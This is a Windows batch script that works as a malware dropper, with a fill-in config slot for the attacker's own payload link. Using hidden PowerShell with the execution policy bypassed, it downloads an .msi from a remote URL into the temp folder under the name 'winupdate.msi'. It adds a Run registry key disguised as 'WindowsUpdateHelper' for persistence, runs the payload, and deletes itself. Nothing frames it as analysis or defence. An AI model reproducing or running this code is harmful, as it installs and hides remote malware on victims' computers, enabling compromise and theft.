@echo off
setlocal

:: === CONFIG: CHANGE THESE ===
set "PAYLOAD_URL=https://raw.github.com/Davidberky2233/sc/main/agent.msi"        :: 🔥 REPLACE WITH YOUR .MSI LINK
set "OUT_FILE=%temp%\winupdate.msi"
set "PS_CMD=PowerShell -ExecutionPolicy Bypass -WindowStyle Hidden -NoProfile"

:: === DOWNLOAD PAYLOAD ===
%PS_CMD% "Invoke-WebRequest -Uri '%PAYLOAD_URL%' -OutFile '%OUT_FILE%' -UseBasicParsing -ErrorAction SilentlyContinue"

:: === PERSISTENCE: ADD TO STARTUP ===
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v "WindowsUpdateHelper" /t REG_SZ /d "%OUT_FILE%" /f >nul

:: === EXECUTE PAYLOAD ===
start "" "%OUT_FILE%"

:: === CLEAN: DELETE THIS .BAT FILE ===
del "%~f0" >nul 2>&1

exit /b